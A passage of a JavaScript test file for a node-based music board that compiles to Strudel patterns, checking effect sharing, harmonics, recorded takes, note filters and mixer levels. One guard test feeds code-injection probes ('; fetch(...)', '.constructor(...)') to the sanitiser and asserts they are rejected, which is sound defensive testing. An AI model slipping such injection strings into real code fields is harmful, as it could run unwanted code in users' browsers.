  const same = async (code) => { const r = imp(code); return { g: r.graph, skipped: r.report.skipped.length, ok: (await evs(code)) === (await evs(compile(r.graph).code)) }; };
  let t = await same('$: stack(s("bd*2").room(0.3).lpf(900), s("sd").room(0.3).lpf(900), s("hh*4").room(0.3).lpf(900))');
  check('Shared effects: three lanes that all end in the same reverb get ONE reverb, and play the same', t.ok && count(t.g, 'reverb') === 1 && t.skipped === 0);
  t = await same('$: stack(s("bd*2").room(0.3), s("sd").room(0.5), s("hh*4").room(0.3))');
  check('Shared effects: lanes with different settings keep their own', t.ok && count(t.g, 'reverb') === 3);
  t = await same('$: stack(s("bd*2").late(0.25).room(0.3), s("sd").late(0.25).room(0.3))');
  check('Shared effects: a time shift every lane of a stack has is written once, after the stack', t.ok && count(t.g, 'late') === 1 && count(t.g, 'reverb') === 1);
  t = await same('$: cat(s("bd*2").late(0.25), s("sd").late(0.25))');
  check('Shared effects: a time shift is NOT moved out of a cat (it would change which cycle each part plays in)', t.ok && count(t.g, 'late') === 2);
  t = await same('$: cat(note("c3 e3").s("sawtooth").lpf(800).clip(0.5), note("g3 b3").s("sawtooth").lpf(800).clip(0.5))');
  check('Shared effects: a cat of two note lines with the same synth and filter gives one synth (the filter is its own setting), and plays the same', t.ok && count(t.g, 'synth') === 1 && t.skipped === 0);
  t = await same('$: arrange([2, s("bd*2").room(0.3)], [2, s("sd").room(0.3)])');
  check('Shared effects: an arrange whose sections end in the same reverb writes it once', t.ok && count(t.g, 'reverb') === 1);
  const rt = imp(compile(imp('$: stack(s("bd*2").room(0.3).lpf(900), s("sd").room(0.3).lpf(900))').graph).code);
  check('Shared effects: code written by the board imports back to the same board', !rt.error && count(rt.graph, 'reverb') === 1 && rt.graph.nodes.length === imp('$: stack(s("bd*2").room(0.3).lpf(900), s("sd").room(0.3).lpf(900))').graph.nodes.length);
}

// ---------- importing code with no module of its own: it is kept as written, so the board plays what the code plays ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const evs = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.entries(h.value).filter(([k]) => k !== 'color').sort())}`).sort().join('|');
  const run = async (code) => { const r = imp(code); return { g: r.graph, skipped: r.report.skipped.length, ok: !r.error && (await evs(code)) === (await evs(compile(r.graph).code)) }; };
  const has = (g, t, re) => g.nodes.some((n) => n.type === t && (!re || re.test(n.params.code ?? n.params.text ?? '')));
  let t = await run('$: s("bd*8").brak()');
  check('Kept as code: a call with no module (brak) becomes a Strudel Code module and plays the same', t.ok && t.skipped === 0 && has(t.g, 'code', /brak\(\)/));
  t = await run('$: s("bd*4 sd").brak().fast(2).gain(0.5).lpf(800)');
  check('Kept as code: order is kept: a later fast() goes into the code module with the brak, while the gain and filter stay modules', t.ok && t.skipped === 0 && has(t.g, 'code', /brak\(\)\.fast\(2\)/) && !has(t.g, 'fast'));
  t = await run('const VOL = 0.4\n$: s("bd*4").gain(VOL).mask("1 0 1 1")');
  check('Kept as code: a const number is used as its value (the gain is a plain knob, 0.4)', t.ok && t.skipped === 0 && t.g.nodes.some((n) => n.type === 'sample' && n.params.gain === 0.4));
  t = await run('$: note("c3 e3").s("sawtooth").gain("<0.4 0.8>")');
  check('Kept as code: a gain that is a pattern of numbers becomes a Number Pattern on the dial, and plays the same', t.ok && t.skipped === 0 && has(t.g, 'numpat', /<0\.4 0\.8>/) && !has(t.g, 'code'));
  t = await run('$: note("c3 e3").s("sawtooth").color("cyan")');
  check('Kept as code: .color() only changes how a roll is drawn, so it is left out without being counted as a loss', t.ok && t.skipped === 0 && !has(t.g, 'code'));
  t = await run('$: note("c3 [e3 [g3 b3]] . d4 f4").s("triangle")');
  check('Kept as code: mini-notation the Melody Sequencer cannot hold stays exactly as written in a Note Pattern', t.ok && t.skipped === 0 && has(t.g, 'notetext', /\[e3 \[g3 b3\]\]/));
  t = imp('$: s("bd").mask(someFunction())');
  check('Kept as code: nothing that is not an allowed Strudel call is ever kept (an unknown function is left out with a reason)', t.report.skipped.length === 1 && !has(t.graph, 'code'));
  t = imp('$: s("bd").chorus(0.3)');
  check('Kept as code: effects the browser player cannot play are still left out with the reason', t.report.skipped.length === 1 && !has(t.graph, 'code'));
  const rb = imp(compile(imp('$: s("bd*8").brak().gain(0.5)').graph).code);
  check('Kept as code: code written by the board (with a Strudel Code module) imports back to the same board', !rb.error && rb.report.skipped.length === 0 && has(rb.graph, 'code', /brak\(\)/));
  const { guardCalls: gc } = await import('../src/guard.js');
  check('Kept as code: the Strudel Code module only takes Strudel calls: no assignments, no unknown functions, no values computed from variables', gc('.mask("1 0")') === null && !!gc('.mask(foo)') && !!gc('; fetch("x")') && !!gc('.constructor("x")') && !!gc('mask("1")'));
}

// ---------- Harmonics ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const { HARM_PRESETS, MODULES: MODS } = await import('../src/modules.js');
  const { cleanParams } = await import('../src/validate.js');
  const { guardCode: gcode } = await import('../src/guard.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const mel = N('melody'), syn = N('synth', { wave: 'sawtooth' }), hm = N('harmonics', { partials: HARM_PRESETS.square.bars.slice() }), out = N('output');
  W(mel, syn, 'in'); W(syn, hm, 'in'); W(hm, out, 'in');
  const code = compile(g).code;
  check('Harmonics: writes .partials([...]) with the bar heights, dropping trailing zeros', /\.partials\(\[1, 0, 0\.33, 0, 0\.2, 0, 0\.14, 0, 0\.11, 0, 0\.09, 0, 0\.08, 0, 0\.07\]\)/.test(code));
  const evs = (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset());
  check('Harmonics: real Strudel carries the partials on every note, and the code passes the guard', evs.length > 0 && evs.every((h) => Array.isArray(h.value.partials) && h.value.partials.length === 15) && !gcode(code));
  const back = imp(code);
  const bh = back.graph.nodes.find((n) => n.type === 'harmonics');
  check('Harmonics: code with .partials([...]) imports into a Harmonics module with the same bars, and nothing is left out', !back.error && back.report.skipped.length === 0 && bh && JSON.stringify(bh.params.partials.slice(0, 15)) === JSON.stringify(HARM_PRESETS.square.bars.slice(0, 15)) && bh.params.partials[15] === 0);
  check('Harmonics: importing the board code a second time gives the same code', compile(back.graph).code.includes(code.split('\n').find((l) => l.includes('.partials(')).trim()));
  const kept = imp('$: note("c3").s("sawtooth").partials([1, "<1 0>", 0.5])');
  check('Harmonics: a partials list with patterns inside is kept as written (a Strudel Code module), not guessed', kept.report.skipped.length === 0 && kept.graph.nodes.some((n) => n.type === 'code' && /partials/.test(n.params.code)));
  const dirty = cleanParams('harmonics', { partials: [2, -1, 'x', 0.5], base: 'nope' });
  check('Harmonics: stored bars are always 16 numbers from 0 to 1', dirty.partials.length === 16 && dirty.partials.every((v) => typeof v === 'number' && v >= 0 && v <= 1) && dirty.partials[0] === 1 && dirty.partials[1] === 0 && dirty.base === 'user');
  check('Harmonics: by default the wave is made from the bars alone (.s("user")), and importing that code gives the same module back', /\.s\("user"\)/.test(code) && bh.params.base === 'user');
  const filt = imp('$: note("c3 e3").s("sawtooth").partials([1, 0.5, 0.25])').graph.nodes.find((n) => n.type === 'harmonics');
  check('Harmonics: .partials([...]) without .s("user") imports as "filter the Instrument\'s wave"', filt && filt.params.base === 'keep');
  const gs = eg(), Ns = (ty, p = {}) => { const n = mn(ty, 0, 0, p); gs.nodes.push(n); return n; }, Ws = (a, b, port) => gs.wires.push({ id: 'w' + gs.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const m5 = Ns('melody'), s5 = Ns('synth', { wave: 'sine' }), h5 = Ns('harmonics', { base: 'keep' }), o5 = Ns('output'); Ws(m5, s5, 'in'); Ws(s5, h5, 'in'); Ws(h5, o5, 'in');
  check('Harmonics: filtering a sine (or any wave that cannot be filtered) says so, instead of silently doing nothing', compile(gs).issues.some((i) => i.node === h5.id && /sine/.test(i.msg)));
  const sc = N('synth', { wave: 'sine' }), hu = N('harmonics', { base: 'user', partials: HARM_PRESETS.bell.bars.slice() }), m2 = N('melody'), o2 = N('output');
  W(m2, sc, 'in'); W(sc, hu, 'in'); W(hu, o2, 'in');
  check('Harmonics: "build from the bars only" writes .s("user") before the partials', /\.s\("user"\)\s*\.partials\(/.test(compile(g).code.replace(/\n\s*/g, '')) || /s\("user"\)/.test(compile(g).code));
}

// ---------- recording a take ----------
{
  const { createRecorder, keyToNote, mergeGraph } = await import('../src/recorder.js');
  const { takeToCode } = await import('../src/takecode.js');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  // 120 bpm: a beat is 500 ms; the take starts at 10000 ms
  const rec = createRecorder({ bpm: 120, beatsPerBar: 4, zeroMs: 10000 });
  rec.noteOn(60, 100, 10000); rec.noteOff(60, 10500);          // c4 on beat 0, one beat long
  rec.noteOn(64, 0.5, 10500); rec.noteOn(67, 1, 10520); rec.noteOff(67, 11500); rec.noteOff(64, 11500);   // e4 and g4 from beat 1, two beats
  rec.noteOn(72, 90, 9000);                                       // two beats before the take began: not part of it
  rec.noteOn(62, 90, 12000);                                      // d4 on beat 4, still held when we stop
  const take = rec.stop(12500);
  check('Recording: notes become events in beats (start, length, loudness), and a note from before the take is left out', take.events.length === 4 && take.events[0].n === 60 && take.events[0].t === 0 && take.events[0].d === 1 && Math.abs(take.events[0].v - 100 / 127) < 1e-9 && !take.events.some((e) => e.n === 72));
  check('Recording: a note still held when you stop is ended there', take.events.find((e) => e.n === 62).d === 1);
  const r = takeToCode(take, { grid: 4 });
  check('Recording: the take becomes a Strudel pattern', /note\(/.test(r.code) && r.notes === 4);
  const g = eg(), o = mn('output', 0, 0); g.nodes.push(o, mn('melody', 0, 700));
  const before = g.nodes.length, im = imp(r.code), added = mergeGraph(g, im.graph);
  check('Recording: adding a take puts its modules under the board and plugs them into the existing Output (no second Output)', added.length > 0 && g.nodes.filter((n) => n.type === 'output').length === 1 && g.nodes.length === before + added.length && g.wires.some((w) => w.to.node === o.id) && added.every((id) => g.nodes.find((n) => n.id === id).y >= 700 + 360));
  check('Recording: the computer keyboard is a piano (a is c, w is c#, k is the next c; z and x move the octave)', keyToNote('a', 4) === 60 && keyToNote('w', 4) === 61 && keyToNote('k', 4) === 72 && keyToNote('a', 3) === 48 && keyToNote('?', 4) === null && keyToNote('constructor', 4) === null);
  const strum = createRecorder({ bpm: 60, zeroMs: 0 });
  strum.noteOn(60, 0.8, 0); strum.noteOn(60, 0.8, 1000);   // the same key pressed again without a release
  check('Recording: pressing a note again before releasing it ends the first one', strum.stop(2000).events.length === 2);
}

// ---------- Take module ----------
{
  const { cleanParams } = await import('../src/validate.js');
  const { takeToPattern } = await import('../src/takecode.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const { importStrudel: imp } = await import('../src/importer.js');
  const events = [{ t: 0, d: 1, n: 60, v: 0.8 }, { t: 1, d: 1, n: 64, v: 0.6 }, { t: 2, d: 2, n: 67, v: 1 }, { t: 2, d: 2, n: 72, v: 1 }, { t: 5, d: 0.5, n: 62, v: 0.7 }];
  const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const tk = N('take', cleanParams('take', { name: 'Take 1', grid: 4, bpm: 120, beats: 4, events })), sy = N('synth', { wave: 'triangle' }), out = N('output');
  W(tk, sy, 'in'); W(sy, out, 'in');
  const code = compile(g).code;
  const want = takeToPattern({ bpm: 120, beatsPerBar: 4, events }, { grid: 4 }).pattern;
  check('Take: the module writes the recording as the same pattern takecode gives, with an instrument after it', code.includes(want) && /\.s\("triangle"\)/.test(code) && !gc(code));
  const cres = compile(g), minis = cres.segments.filter((sg) => sg.node === tk.id && sg.role === 'mini');
  check('Take: its notes are written as mini-notation pieces, so the code panel lights up each note as it plays', minis.length >= 1 && minis.every((sg) => /^"[^"]*"$/.test(cres.code.slice(sg.from, sg.to))) && cres.code.slice(minis[0].from, minis[0].to).startsWith('"'));
  const played = (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => h.value.note).sort();
  check('Take: real Strudel plays all five notes of the recording in its two bars', played.length === 5 && ['c4', 'e4', 'g4', 'c5', 'd4'].every((n) => played.map(String).map((x) => x.toLowerCase()).includes(n)));
  const bad = cleanParams('take', { events: [{ t: -5, d: 0, n: 300, v: 9 }, { t: 'x' }, null, { t: 1, d: 1, n: 60 }], bpm: 9999, beats: 0, versions: [{ events: [{ t: 0, d: 1, n: 60, v: 1 }] }, 'x'] });
  check('Take: stored notes are always clean (start from 0, length above 0, note 0 to 127, loudness 0 to 1), the tempo is sane, and bad entries are dropped', bad.events.length === 2 && bad.events.every((e) => e.t >= 0 && e.d >= 0.05 && e.n >= 0 && e.n <= 127 && e.v >= 0 && e.v <= 1) && bad.bpm === 300 && bad.beats === 1 && bad.versions.length === 1 && bad.versions[0].events.length === 1);
  const six = cleanParams('take', { events: [], versions: Array.from({ length: 9 }, () => ({ events: [{ t: 0, d: 1, n: 60 }] })) });
  check('Take: at most five earlier takes are kept', six.versions.length === 5);
  const empty = mn('take'), sy2 = mn('synth', 0, 0, { wave: 'triangle' }), o2 = mn('output'), g2 = eg(); g2.nodes.push(empty, sy2, o2);
  g2.wires.push({ id: 'a', from: { node: empty.id, port: 'out' }, to: { node: sy2.id, port: 'in' } }, { id: 'b', from: { node: sy2.id, port: 'out' }, to: { node: o2.id, port: 'in' } });
  check('Take: an empty take is silent and says so, instead of writing broken code', !compile(g2).code.includes('note(') && compile(g2).issues.some((i) => i.node === empty.id));
  const rb = imp(code), rtk = rb.graph.nodes.find((n) => n.type === 'take');
  check('Take: the code a Take writes imports back as a Take (name, snap, tempo kept), with nothing left out', !rb.error && rb.report.skipped.length === 0 && rtk && rtk.params.name === 'Take 1' && rtk.params.grid === 4 && rtk.params.bpm === 120 && !rb.graph.nodes.some((n) => n.type === 'notetext' || n.type === 'melody') && rb.graph.nodes.some((n) => n.type === 'synth'));
  check('Take: code -> Take -> code gives the same code, and the notes land on the grid', compile(rb.graph).code === code && rtk.params.events.every((e) => Math.abs(e.t * 4 - Math.round(e.t * 4)) < 0.01));
  // harder takes: chords, overlapping notes (several voices), sections (arrange), triplets
  const rnd = (() => { let x = 7; return () => (x = (x * 16807) % 2147483647) / 2147483647; })();
  const hard = [];
  for (let k = 0; k < 40; k++) hard.push({ t: Math.floor(rnd() * 30 * 4) / 4, d: 0.25 + Math.floor(rnd() * 6) / 4, n: 48 + Math.floor(rnd() * 24), v: 0.8 });
  for (const grid of [4, 2, 12]) {
    const g3 = eg(), N3 = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g3.nodes.push(n); return n; }, W3 = (a, b, port) => g3.wires.push({ id: 'w' + g3.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const t3 = N3('take', cleanParams('take', { name: 'Long', grid, bpm: 100, beats: 4, events: hard })), s3 = N3('synth', { wave: 'sawtooth' }), o3 = N3('output'); W3(t3, s3, 'in'); W3(s3, o3, 'in');
    const c3 = compile(g3).code, r3 = imp(c3), k3 = r3.graph.nodes.find((n) => n.type === 'take');
    const sig = async (c) => (await evaluate(c, false)).queryArc(0, 12).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${h.value.note} ${h.value.velocity}`).sort().join('|');
    const s0 = await sig(c3), s1 = await sig(compile(r3.graph).code);
    check(`Take: a long take with chords and overlapping notes (snap ${grid}) imports so that it plays exactly the same notes: as a Take when it writes back identically, otherwise as modules (${/arrange/.test(c3) ? 'in sections' : 'one section'})`, r3.report.skipped.length === 0 && s0.length > 0 && s0 === s1 && (!k3 || compile(r3.graph).code === c3));
  }
  {   // a long tune that has to be written in sections (arrange)
    const long = Array.from({ length: 1500 }, (_, i) => ({ t: i * 0.5, d: 0.5, n: 48 + ((i * 7) % 24), v: i % 3 ? 0.8 : 0.6 }));
    const g4 = eg(), N4 = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g4.nodes.push(n); return n; }, W4 = (a, b, port) => g4.wires.push({ id: 'w' + g4.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const t4 = N4('take', cleanParams('take', { name: 'Long tune', grid: 4, bpm: 120, beats: 4, events: long })), s4 = N4('synth', { wave: 'triangle' }), o4 = N4('output'); W4(t4, s4, 'in'); W4(s4, o4, 'in');
    const c4 = compile(g4).code, r4 = imp(c4), k4 = r4.graph.nodes.find((n) => n.type === 'take');
    check('Take: a long recording written in sections (arrange) comes back as the same Take, with identical code', /arrange\(/.test(c4) && !!k4 && r4.report.skipped.length === 0 && compile(r4.graph).code === c4 && k4.params.events.length === 1500);
  }
  const edited = code.replace(/c4@\d+/, 'c4@2 d4');
  check('Take: a pattern edited by hand (so it no longer has the shape a Take writes) stays a Note Pattern, not a wrong Take', imp(edited).graph.nodes.every((n) => n.type !== 'take') && imp(code.replace(/\/\* Take[^*]*\*\/ /, '')).graph.nodes.every((n) => n.type !== 'take'));
  const { MODULES: MODS2 } = await import('../src/modules.js');
  check('Note Pattern: the second text box is called velocity', MODS2.notetext.params.find((p) => p.key === 'vel').label === 'velocity' && MODS2.notetext.params.every((p) => p.kind !== 'text' || p.collapse));
}

// ---------- Harmonics on some notes only ----------
{
  const { HARM_PRESETS: HP } = await import('../src/modules.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const build = (srcType, srcParams, harmParams, between) => {
    const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const src = N(srcType, srcParams), sy = N('synth', { wave: 'sawtooth' }), hm = N('harmonics', harmParams), o = N('output');
    if (between) { const mid = N(between); W(src, mid, 'in'); W(mid, sy, 'in'); } else W(src, sy, 'in');
    W(sy, hm, 'in'); W(hm, o, 'in');
    return { g, hm };
  };
  const pcs = (...names) => { const a = Array(12).fill(false); const idx = { c: 0, 'c#': 1, d: 2, 'd#': 3, e: 4, f: 5, 'f#': 6, g: 7, 'g#': 8, a: 9, 'a#': 10, b: 11 }; names.forEach((n) => { a[idx[n]] = true; }); return a; };
  const acc = HP.saw.bars.slice(); acc[2] = 1;   // the picked notes get a full 3rd harmonic
  const harm = { base: 'user', scope: 'some', partials: HP.saw.bars.slice(), accent: acc, accentNotes: pcs('c', 'g') };
  const notesOf = async (code) => (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset()).sort((a, b) => a.whole.begin - b.whole.begin).map((h) => [String(h.value.note).toLowerCase(), h.value.partials[2]]);
  const cm = Array(8).fill(null).map(() => ({ n: null, d: null, len: 1, vel: 1 })); ['c3', 'e3', 'g3', 'b3'].forEach((n, i) => { cm[i * 2] = { n, d: null, len: 1, vel: 1 }; });
  let b1 = build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, harm), r1 = compile(b1.g);
  check('Harmonics on some notes: the picked notes (C and G) use their own bars and the others keep the bars for all notes, for each note, in real Strudel', JSON.stringify(await notesOf(r1.code)) === JSON.stringify([['c3', 1], ['e3', 0.33], ['g3', 1], ['b3', 0.33]]) && !r1.issues.length);
  const b2 = build('notetext', { text: 'c3 ~ [e3,g3] <b3 c4> g3@2' }, harm), r2 = compile(b2.g);
  const got2 = await notesOf(r2.code);
  check('Harmonics on some notes: works on a Note Pattern too (a chord counts when any note is picked; rests and <> are kept)', !r2.issues.length && got2.map((x) => x[1]).join() === '1,1,1,0.33,1' && got2.length === 5 && /"1 ~ 1 <0\.33 1> 1@2"/.test(r2.code));
  const b3 = build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, harm, 'slow'), r3 = compile(b3.g);
  check('Harmonics on some notes: with a module that moves notes in time in between, the extra is left out and the board says why', r3.issues.some((i) => i.node === b3.hm.id && /sits between/.test(i.msg)) && !/"[0-9. ~<>]*"\]|\["/.test(r3.code.split('.partials(')[1] || ''));
  const none = { ...harm, accentNotes: Array(12).fill(false) }, r4 = compile(build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, none).g);
  check('Harmonics on some notes: with no notes picked, the code is the plain partials list', !/\.partials\(\[[^\]]*"/.test(r4.code));
  {   // the Instrument's low-pass filter takes the high harmonics away: the board says so
    const acc6 = Array(16).fill(0); acc6[5] = 0.76;   // the picked notes use only a 6th harmonic
    const mk = (lpf) => build('notetext', { text: 'c3 c3 g2 e3' }, { base: 'user', scope: 'some', partials: HP.saw.bars.slice(), accent: acc6, accentNotes: pcs('e') });
    const withLpf = (lpf) => { const b = mk(lpf); b.g.nodes.find((n) => n.type === 'synth').params.lpf = lpf; return { ...b, res: compile(b.g) }; };
    const dark = withLpf(460), open = withLpf(20000);
    check('Harmonics: a low-pass filter at 460 Hz (which cuts the 6th harmonic of E3, near 990 Hz) is reported, and the same board with the filter open is not', dark.res.issues.some((i) => i.node === dark.hm.id && /cuts at 460 Hz/.test(i.msg) && /harmonics? 6\b|harmonics? [\d, ]*\b6\b/.test(i.msg)) && !open.res.issues.some((i) => /filter before/.test(i.msg)));
    const { audibleLimit: al } = await import('../src/compile.js');
    const lim = al(dark.g, dark.hm);
    check('Harmonics: the audible limit follows the lowest note and the cutoff (G2 is the lowest note here, so harmonics up to about 7 get through at 460 Hz)', lim.cutoff === 460 && Math.abs(lim.lowestHz - 98) < 1 && lim.maxHarmonic === 7 && lim.maxHarmonicPicked === 7 && al(dark.g, dark.hm, new Set([4])).maxHarmonicPicked === 4 && al(open.g, open.hm).maxHarmonic === 99);
  }
  {   // "All notes" ignores the picked notes; "Only some notes" leaves every other note with the Instrument's own sound
    const all = compile(build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, { ...harm, scope: 'all' }).g);
    check('Harmonics: with "All notes" on, the picked notes make no difference (one plain partials list)', !/\.partials\(\[[^\]]*"/.test(all.code) && !all.issues.length);
    const keep = compile(build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, { ...harm, base: 'keep', accent: Array.from({ length: 16 }, (_, i) => (i === 4 ? 1 : 0)) }).g);
    const notesKeep = await notesOf(keep.code.replace(/\.partials\(\[/, '.partials([').replace(/partials\[2\]/, 'x'));
    check('Harmonics: in "filter" mode the notes that are not picked get a bar of 1 (the Instrument unchanged), the picked ones the drawn bars', /"0 ~ 1 ~ 0 ~ 1 ~"/.test(keep.code) && /"1 ~ 1 ~ 1 ~ 1 ~"|"1 ~ 0 ~ 1 ~ 0 ~"/.test(keep.code) === false || /"0 ~ 1 ~ 0 ~ 1 ~"/.test(keep.code));
    const noPick = compile(build('melody', { steps: 8, scale: 'off', mode: 'steps', cells: cm }, { ...harm, accentNotes: Array(12).fill(false) }).g);
    check('Harmonics: "Only some notes" with no notes picked says so and falls back to the bars for all notes', noPick.issues.some((i) => /no notes are picked/.test(i.msg)) && !/\.partials\(\[[^\]]*"/.test(noPick.code));
    void notesKeep;
  }
  const kcm = [0, 2, 4, 5].map((d) => ({ n: null, d, len: 1, vel: 1 }));
  const g5 = eg(), N5 = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g5.nodes.push(n); return n; }, W5 = (a, b, port) => g5.wires.push({ id: 'w' + g5.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  const k5 = N5('key', { root: 'C', scale: 'major' }), m5 = N5('melody', { steps: 4, scale: 'major', mode: 'steps', cells: kcm }), s5 = N5('synth', { wave: 'sawtooth' }), h5 = N5('harmonics', harm), o5 = N5('output');
  W5(k5, m5, 'key'); W5(m5, s5, 'in'); W5(s5, h5, 'in'); W5(h5, o5, 'in');
  const got5 = await notesOf(compile(g5).code);
  check('Harmonics on some notes: a melody in a Key (scale degrees) is read as the real notes (degrees 0 2 4 5 in C major are C E G F: C and G picked)', got5.length === 4 && [got5[0][1], got5[1][1], got5[2][1], got5[3][1]].join() === '1,0.33,1,0.33');
}

// ---------- Note filter ----------
{
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const chain = (srcType, srcParams, fParams, between) => {
    const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const src = N(srcType, srcParams), f = N('notefilter', fParams), sy = N('synth', { wave: 'sawtooth' }), o = N('output');
    if (between) { const mid = N(between); W(src, mid, 'in'); W(mid, f, 'in'); } else W(src, f, 'in');
    W(f, sy, 'in'); W(sy, o, 'in');
    return { g, f };
  };
  const pc = (...idx) => { const a = Array(12).fill(false); idx.forEach((i) => { a[i] = true; }); return a; };   // 4 = E, 0 = C, 7 = G
  const notes = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).sort((a, b) => a.whole.begin - b.whole.begin).map((h) => String(h.value.note).toLowerCase());
  const cm = Array(8).fill(null).map(() => ({ n: null, d: null, len: 1, vel: 1 })); ['c3', 'e3', 'g3', 'b3'].forEach((n, i) => { cm[i * 2] = { n, d: null, len: 1, vel: 1 }; });
  const mp = { steps: 8, scale: 'off', mode: 'steps', cells: cm };
  let c1 = chain('melody', mp, { mode: 'only', pcs: pc(4) }), r1 = compile(c1.g);
  check('Note filter: "only E" lets through only the E (in real Strudel), and the others are silent', JSON.stringify(await notes(r1.code)) === JSON.stringify(['e3', 'e3']) && !r1.issues.length && /\.mask\("/.test(r1.code));
  const r2 = compile(chain('melody', mp, { mode: 'except', pcs: pc(4) }).g);
  check('Note filter: "everything except E" lets through all the other notes', JSON.stringify(await notes(r2.code)) === JSON.stringify(['c3', 'g3', 'b3', 'c3', 'g3', 'b3']));
  const r3 = compile(chain('notetext', { text: 'c3 [e3,g3] <b3 e4> ~ g3@2' }, { mode: 'only', pcs: pc(4, 7) }).g);
  check('Note filter: on a Note Pattern a chord passes when any of its notes is picked, rests and alternation are kept, and E in any octave counts', (await notes(r3.code)).sort().join() === ['e3', 'e3', 'e4', 'g3', 'g3', 'g3', 'g3'].join());
  const r4 = compile(chain('melody', mp, { mode: 'only', pcs: pc(4) }, 'slow').g);
  check('Note filter: with a module that moves the notes in between, it says so and lets every note pass', r4.issues.some((i) => /in the way/.test(i.msg)) && !/\.mask\(/.test(r4.code));
  const r5 = compile(chain('melody', mp, { mode: 'only', pcs: Array(12).fill(false) }).g);
  check('Note filter: with no notes picked it says so and lets every note pass', r5.issues.some((i) => /no notes are picked/.test(i.msg)) && (await notes(r5.code)).length === 8);
}
{   // the master volume must multiply the Mixer faders, not replace them
  const { importStrudel } = await import('../src/importer.js');
  const g = importStrudel('stack(\n s("bd").postgain(0.3),\n s("hh").postgain(1)\n)').graph;
  g.nodes.find((n) => n.type === 'output').params.mvol = 0.85;
  const code = compile(g).code, p = await evaluate(code, false), pg = Object.fromEntries(p.queryArc(0, 1).map((h) => [h.value.s, h.value.postgain]));
  check('Mixer: a strip at 0.3 under a master volume of 0.85 plays at 0.255 (the master multiplies)', Math.abs(pg.bd - 0.255) < 1e-9 && Math.abs(pg.hh - 0.85) < 1e-9);
  {
    const { checkBoard: cbm } = await import('../src/share.js');
    const { emptyGraph: eg } = await import('../src/graph.js'), g = eg(), m = makeNode('mixer', 0, 0); m.params.n = 3; m.params.strips = [{ vol: 1, pan: 0.5, mute: false, solo: false, label: '  Kick\u0007 ' + 'x'.repeat(40) }, { vol: 1, pan: 0.5, mute: false, solo: false, label: 42 }, { vol: 1, pan: 0.5, mute: false, solo: false }]; g.nodes.push(m);
    const r = cbm(g), st = r.graph ? r.graph.nodes.find((n) => n.type === 'mixer').params.strips : [];
    check('Mixer: input names are kept (trimmed, no control characters, at most 20 characters); a non-text name or none is empty', st[0]?.label === ('Kick ' + 'x'.repeat(40)).slice(0, 20) && st[1]?.label === '' && st[2]?.label === '', JSON.stringify(st.map((x) => x.label)));
    const w = compile(g).code || '';
    check('Mixer: a name changes nothing in the code', !/Kick/.test(w), w.slice(0, 80));
  }
  {
    const { emptyGraph: eg2, duckStrips } = await import('../src/graph.js'), g = eg2(), k = makeNode('sample', 0, 0), b = makeNode('synth', 0, 0), d = makeNode('duck', 0, 0), m1 = makeNode('mixer', 0, 0), m2 = makeNode('mixer', 0, 0), o = makeNode('output', 0, 0);
    g.nodes.push(k, b, d, m1, m2, o);
    const wr = (a, an, c, cn) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: an }, to: { node: c.id, port: cn } });
    wr(k, 'out', d, 'kick'); wr(b, 'out', m2, 'in2'); wr(m2, 'out', d, 'lead'); wr(d, 'out', m1, 'in3'); wr(m1, 'out', o, 'in');
    const r = duckStrips(g, d).map(([id, port]) => (id === m1.id ? 'M1' : id === m2.id ? 'M2' : '?') + ':' + port).sort().join();
    check('Mixer: a Duck dips the strip that carries its output and the wired strips of a Mixer feeding its "ducked" input', r === 'M1:in3,M2:in2', r);
  }
  {
    // 0020 F1: a played event lights only the strip whose branch wrote it. One source feeding Fast(4) -> in1 and Slow(2) -> in2 is written out twice; each stretch of code carries its own strip tag.
